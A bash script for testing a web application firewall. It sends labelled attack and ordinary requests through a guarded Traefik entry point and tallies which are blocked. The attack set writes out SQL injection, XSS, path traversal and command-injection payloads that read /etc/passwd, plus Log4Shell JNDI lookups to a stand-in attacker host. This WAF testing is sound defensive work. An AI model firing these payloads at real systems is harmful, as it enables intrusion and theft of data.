#!/usr/bin/env bash
# Sends 14 attack requests and 11 ordinary requests through the guarded Traefik entry point
# and prints, for each, the HTTP status and (if blocked) the rule the WAF named.
#
# Usage: probes.sh <host:port of the guarded entry point> <decision log>
#   <decision log> is the standard output of `decide -decisions blocked`: one JSON line
#   for every request it refused, or the decision log of thyreos's service.
#
# `./run.sh probes` starts everything and calls this script. Needs curl and python3.

set -u
TARGET=${1:?host:port of the guarded entry point}
LOG=${2:?decision log file}

# Requests go out under a host name, as real ones do. A Host header that is a bare IP
# address is itself something the rule set scores (rule 920350).
SITE=shop.example.test
PORT=${TARGET##*:}
P="http://$SITE:$PORT"

attacks=0 attacks_blocked=0 ordinary=0 ordinary_blocked=0

probe() { # kind (attack|ordinary), label, then curl arguments
  local kind=$1 label=$2; shift 2
  local before code why
  before=$(wc -l < "$LOG")
  code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 --connect-to "$SITE:$PORT:$TARGET" "$@" 2>/dev/null)
  # The log is written after the answer. For a refusal, wait for its line.
  for _ in $(seq 20); do
    sleep 0.05
    [ "$code" = 200 ] || [ "$(wc -l < "$LOG")" -gt "$before" ] && break
  done
  why=$(tail -n +$((before + 1)) "$LOG" | python3 -c '
import sys, json
out = []
for line in sys.stdin:
    try:
        d = json.loads(line)
    except ValueError:
        continue
    if "rule" in d:
        out.append(d["rule"])
    elif "decision" in d:  # the log of the thyreos service
        ms = [m for m in d["decision"].get("matches", []) if not 949000 <= m["rule_id"] < 960000]
        out.append(" + ".join("%d %s" % (m["rule_id"], m["message"]) for m in ms[:3]))
print("; ".join(out))')
  if [ "$kind" = attack ]; then
    attacks=$((attacks + 1)); [ "$code" = 403 ] && attacks_blocked=$((attacks_blocked + 1))
  else
    ordinary=$((ordinary + 1)); [ "$code" != 200 ] && ordinary_blocked=$((ordinary_blocked + 1))
  fi
  printf '%-4s | %-52s | %s\n' "$code" "$label" "$why"
}

CHROME_UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# The sample token from jwt.io.
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c'

echo "===== A. ATTACKS (a WAF should answer 403) ====="
probe attack "SQL injection in query: id=1' OR 1=1--"              -G --data-urlencode "id=1' OR 1=1--" "$P/api/users"
probe attack "SQL injection in query: UNION SELECT ... FROM users" -G --data-urlencode "q=1 UNION SELECT password FROM users" "$P/search"
probe attack "SQL injection in query: id=1' OR '1'='1"             -G --data-urlencode "id=1' OR '1'='1" "$P/api/user"
probe attack "SQL injection in form body: username=admin' OR ..."  -X POST -d "username=admin' OR '1'='1&password=x" "$P/login"
probe attack "SQL injection in a custom header"                    -H 'X-Search: 1 UNION SELECT 1' "$P/"
probe attack "XSS in query: q=<script>alert(1)</script>"           -G --data-urlencode "q=<script>alert(1)</script>" "$P/"
probe attack "XSS in query: text=<script>alert(\"XSS\")</script>"  -G --data-urlencode 'text=<script>alert("XSS")</script>' "$P/api/comment"
probe attack "XSS in JSON body"                                    -X POST -H 'Content-Type: application/json' -d '{"comment":"<script>alert(document.cookie)</script>"}' "$P/api/comment"
probe attack "Path traversal in query: path=../../etc/passwd"      "$P/api/file?path=../../etc/passwd"
probe attack "Path traversal in path: /static/../../etc/passwd"    --path-as-is "$P/static/../../etc/passwd"
probe attack "Command injection in query: ;cat /etc/passwd"        -G --data-urlencode 'host=127.0.0.1;cat /etc/passwd' "$P/ping"
probe attack "Log4Shell in query: \${jndi:ldap://...}"             -G --data-urlencode 'x=${jndi:ldap://evil.example/a}' "$P/"
probe attack "Log4Shell in a custom header"                        -H 'X-Api-Version: ${jndi:ldap://evil.example/a}' "$P/"
probe attack "Scanner user agent: sqlmap"                          -A 'sqlmap/1.7.2#stable (https://sqlmap.org)' "$P/"
echo
echo "===== B. ORDINARY TRAFFIC (should answer 200) ====="
probe ordinary "plain GET /api/test"                               "$P/api/test"
probe ordinary "Browser: typed URL (no Referer)"                   -A "$CHROME_UA" -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8' -H 'Accept-Language: en-US,en;q=0.9' -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"' -H 'sec-ch-ua-platform: "Linux"' -H 'Upgrade-Insecure-Requests: 1' -H 'Sec-Fetch-Site: none' -H 'Sec-Fetch-Mode: navigate' "$P/"
probe ordinary "Browser: link from a search engine (Referer)"      -A "$CHROME_UA" -H 'Referer: https://www.google.com/' "$P/"
probe ordinary "Browser: fetch() from the same site"               -A "$CHROME_UA" -H 'Accept: */*' -H "Referer: $P/" -H 'Sec-Fetch-Site: same-origin' "$P/api/test"
probe ordinary "Single-page app calling the API cross-origin"      -A "$CHROME_UA" -H 'Origin: https://app.example.com' -H 'Content-Type: application/json' -X POST -d '{"qty":2}' "$P/api/cart"
probe ordinary "API call with a JWT bearer token"                  -H "Authorization: Bearer $JWT" "$P/api/me"
probe ordinary "JSON body with plain words"                        -X POST -H 'Content-Type: application/json' -d '{"name":"test user","note":"this is a test"}' "$P/api/users"
probe ordinary "JSON body: caption 'photo: sunset at the beach'"   -X POST -H 'Content-Type: application/json' -d '{"caption":"photo: sunset at the beach"}' "$P/api/posts"
probe ordinary "XML request body"                                  -X POST -H 'Content-Type: application/xml' -d '<?xml version="1.0"?><order><id>1</id></order>' "$P/api/orders"
probe ordinary "GraphQL query with __typename"                     -X POST -H 'Content-Type: application/json' -d '{"query":"{ user(id:1) { name __typename } }"}' "$P/graphql"
probe ordinary "GET /index.php"                                    "$P/index.php"
echo
echo "attacks blocked: $attacks_blocked of $attacks | ordinary requests blocked: $ordinary_blocked of $ordinary"
